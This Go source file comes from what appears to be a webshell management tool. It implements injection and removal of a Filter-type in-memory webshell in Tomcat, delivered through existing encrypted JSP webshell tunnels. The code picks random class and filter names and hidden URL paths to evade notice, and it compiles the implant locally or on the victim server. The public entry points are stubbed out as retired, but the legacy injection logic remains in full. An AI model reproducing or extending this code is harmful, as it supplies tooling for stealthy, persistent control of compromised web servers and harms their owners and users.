// Package memshell 实现“右键注入内存马”（P1）：
//   - 仅支持 JSP 族卡片（JSP/JSPX）且现有隧道为 ECDH 或 MAGIC（自家协议）；
//   - 注入形态：Filter 型，注册进 Tomcat StandardContext
//     （Tomcat 8/8.5/9 与 Spring Boot 2 内嵌 Tomcat，javax 体系）；
//   - 宿主类与注入器都由本机生成，编译优先在本机 javac 完成，
//     本机无 JDK 时把源码带给目标端 ToolProvider 编译（目标需 JDK）。
//
// 注入器本身是一段 Java payload 源码，经现有 engine.Exec（RawPayload）
// 走 JSP EVAL 编译 + ECDH/MAGIC 隧道下发，与普通命令完全同一条链路。
package memshell

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"math/big"
	"strings"
	"time"

	"aspartame/internal/engine/shell"
	"aspartame/internal/model"
)

const (
	ProtocolECDH  = "ECDH"
	ProtocolMAGIC = "MAGIC"

	injectTimeout = 90 * time.Second
)

// Params 是注入参数。
type Params struct {
	// URLPattern 是内存马监听的路径（必须 / 开头，或以 *. 开头）。
	// 为空时随机生成“/<24位hex>”，尽量避开站点已有路径。
	URLPattern string
}

// Result 是一次成功注入的信息，用于写注入记录。
type Result struct {
	FilterName string `json:"filterName"`
	URLPattern string `json:"urlPattern"`
	ClassName  string `json:"className"`
	Protocol   string `json:"protocol"`
	Output     string `json:"output"`
}

// ExecFunc 把一段 Java payload 源码送进现有 JSP 通道执行并取回响应。
// API 层用 engine.Exec(ctx, card, "", engine.ExecOptions{RawPayload: src, Timeout: t}) 实现。
type ExecFunc func(ctx context.Context, source string, timeout time.Duration) *shell.Response

// Protocol 返回卡片对应的内存马协议（仅 JSP + ECDH/MAGIC）。
func Protocol(card *model.Card) (string, error) {
	if card == nil {
		return "", errors.New("卡片为空")
	}
	switch strings.ToUpper(strings.TrimSpace(card.Type)) {
	case "JSP", "JSPX":
	default:
		return "", fmt.Errorf("内存马当前只支持 JSP/JSPX 卡片（当前: %s）", card.Type)
	}
	switch strings.ToUpper(strings.TrimSpace(card.Encryptor)) {
	case "ECDH":
		return ProtocolECDH, nil
	case "MAGIC":
		return ProtocolMAGIC, nil
	default:
		return "", fmt.Errorf("内存马当前只支持 ECDH/MAGIC 隧道（当前加密器: %s）", card.Encryptor)
	}
}

// Inject 生成并下发 Filter 型内存马注入器。
// ErrRetired 表示内存马注入在编译链路下线后暂不可用。
var ErrRetired = errors.New("内存马注入暂不可用：编译链路已下线，待执行器化重建")

func Inject(ctx context.Context, card *model.Card, p Params, run ExecFunc) (*Result, error) {
	return nil, ErrRetired
}

func injectLegacy(ctx context.Context, card *model.Card, p Params, run ExecFunc) (*Result, error) {
	proto, err := Protocol(card)
	if err != nil {
		return nil, err
	}
	if run == nil {
		return nil, errors.New("执行通道未就绪")
	}
	urlPattern, err := normalizePattern(p.URLPattern)
	if err != nil {
		return nil, err
	}
	className := "AspartameMem" + randHex(6)
	filterName := "af_" + randHex(8)

	var hostSrc string
	switch proto {
	case ProtocolECDH:
		key, err := hmacKey(card)
		if err != nil {
			return nil, err
		}
		hostSrc = ecdhHostSource(className, key)
	case ProtocolMAGIC:
		key, err := hmacKey(card)
		if err != nil {
			return nil, err
		}
		prime, err := magicPrimeDec(card)
		if err != nil {
			return nil, err
		}
		hostSrc = magicHostSource(className, key, prime)
	}

	var classB64, sourceB64 string
	classBytes, javacOK, cerr := compileHost(className+".java", className, hostSrc)
	switch {
	case javacOK && cerr != nil:
		return nil, cerr
	case javacOK:
		classB64 = base64.StdEncoding.EncodeToString(classBytes)
	default:
		// 本机没有 javac：把宿主源码带给目标端编译（目标 Tomcat 需跑在 JDK 上）。
		sourceB64 = base64.StdEncoding.EncodeToString([]byte(hostSrc))
	}

	src := injectorSource(className, filterName, urlPattern, classB64, sourceB64)
	resp := run(ctx, src, injectTimeout)
	out, err := opOutput(resp)
	if err != nil {
		return nil, err
	}
	if !strings.HasPrefix(out, "OK") {
		return nil, fmt.Errorf("注入失败: %s", clip(out, 400))
	}
	return &Result{
		FilterName: filterName,
		URLPattern: urlPattern,
		ClassName:  className,
		Protocol:   proto,
		Output:     out,
	}, nil
}

// Uninstall 按过滤器名卸载内存马（无需重启容器）。
func Uninstall(ctx context.Context, card *model.Card, filterName string, run ExecFunc) (string, error) {
	return "", ErrRetired
}

func uninstallLegacy(ctx context.Context, card *model.Card, filterName string, run ExecFunc) (string, error) {
	if card == nil {
		return "", errors.New("卡片为空")
	}
	switch strings.ToUpper(strings.TrimSpace(card.Type)) {
	case "JSP", "JSPX":
	default:
		return "", fmt.Errorf("内存马卸载只支持 JSP/JSPX 卡片（当前: %s）", card.Type)
	}
	filterName = strings.TrimSpace(filterName)
	if filterName == "" || len(filterName) > 64 || strings.ContainsAny(filterName, "\"\\ \t\r\n") {
		return "", errors.New("过滤器名不合法")
	}
	if run == nil {
		return "", errors.New("执行通道未就绪")
	}
	resp := run(ctx, uninstallSource(filterName), injectTimeout)
	out, err := opOutput(resp)
	if err != nil {
		return "", err
	}
	if !strings.HasPrefix(out, "OK") {
		return out, fmt.Errorf("卸载失败: %s", clip(out, 400))
	}
	return out, nil
}

// hmacKey 提取并校验 32 字节 HMAC 密钥（ECDH/MAGIC 共用）。
func hmacKey(card *model.Card) (string, error) {
	key := strings.TrimSpace(card.HMACKeyBase64)
	if key == "" {
		return "", errors.New("卡片缺少 HMAC 密钥（hmacKeyBase64）：内存马协议必须与卡片一致")
	}
	raw, err := base64.StdEncoding.DecodeString(key)
	if err != nil {
		return "", fmt.Errorf("卡片 HMAC 密钥不是合法 base64: %v", err)
	}
	if len(raw) != 32 {
		return "", fmt.Errorf("卡片 HMAC 密钥必须是 32 字节，当前 %d 字节", len(raw))
	}
	return key, nil
}

// magicPrimeDec 把卡片的 MAGIC 素数（hex）转成宿主模板需要的十进制字符串。
func magicPrimeDec(card *model.Card) (string, error) {
	hexStr := strings.TrimSpace(card.MagicPrimeHex)
	if hexStr == "" {
		return "", errors.New("MAGIC 卡片缺少 magicPrimeHex：内存马协议必须与卡片一致")
	}
	n, ok := new(big.Int).SetString(hexStr, 16)
	if !ok || n.Sign() <= 0 {
		return "", errors.New("magicPrimeHex 不是合法的十六进制整数")
	}
	return n.String(), nil
}

// normalizePattern 校验/生成 Filter 的 URL 模式。
func normalizePattern(p string) (string, error) {
	p = strings.TrimSpace(p)
	if p == "" {
		return "/" + randHex(12), nil
	}
	if !strings.HasPrefix(p, "/") && !strings.HasPrefix(p, "*.") {
		return "", errors.New("URL 模式必须以 / 开头（精确路径）或以 *. 开头（扩展名匹配）")
	}
	if len(p) > 128 {
		return "", errors.New("URL 模式过长")
	}
	for _, r := range p {
		ok := r == '/' || r == '*' || r == '.' || r == '-' || r == '_' ||
			(r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9')
		if !ok {
			return "", fmt.Errorf("URL 模式包含非法字符: %q", r)
		}
	}
	return p, nil
}

func opOutput(resp *shell.Response) (string, error) {
	if resp == nil {
		return "", errors.New("目标无响应")
	}
	out := strings.TrimSpace(resp.Body)
	if out == "" && resp.Err != nil {
		return "", resp.Err
	}
	return out, nil
}

func randHex(n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return strings.Repeat("0", n*2)
	}
	return hex.EncodeToString(b)
}

func clip(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}
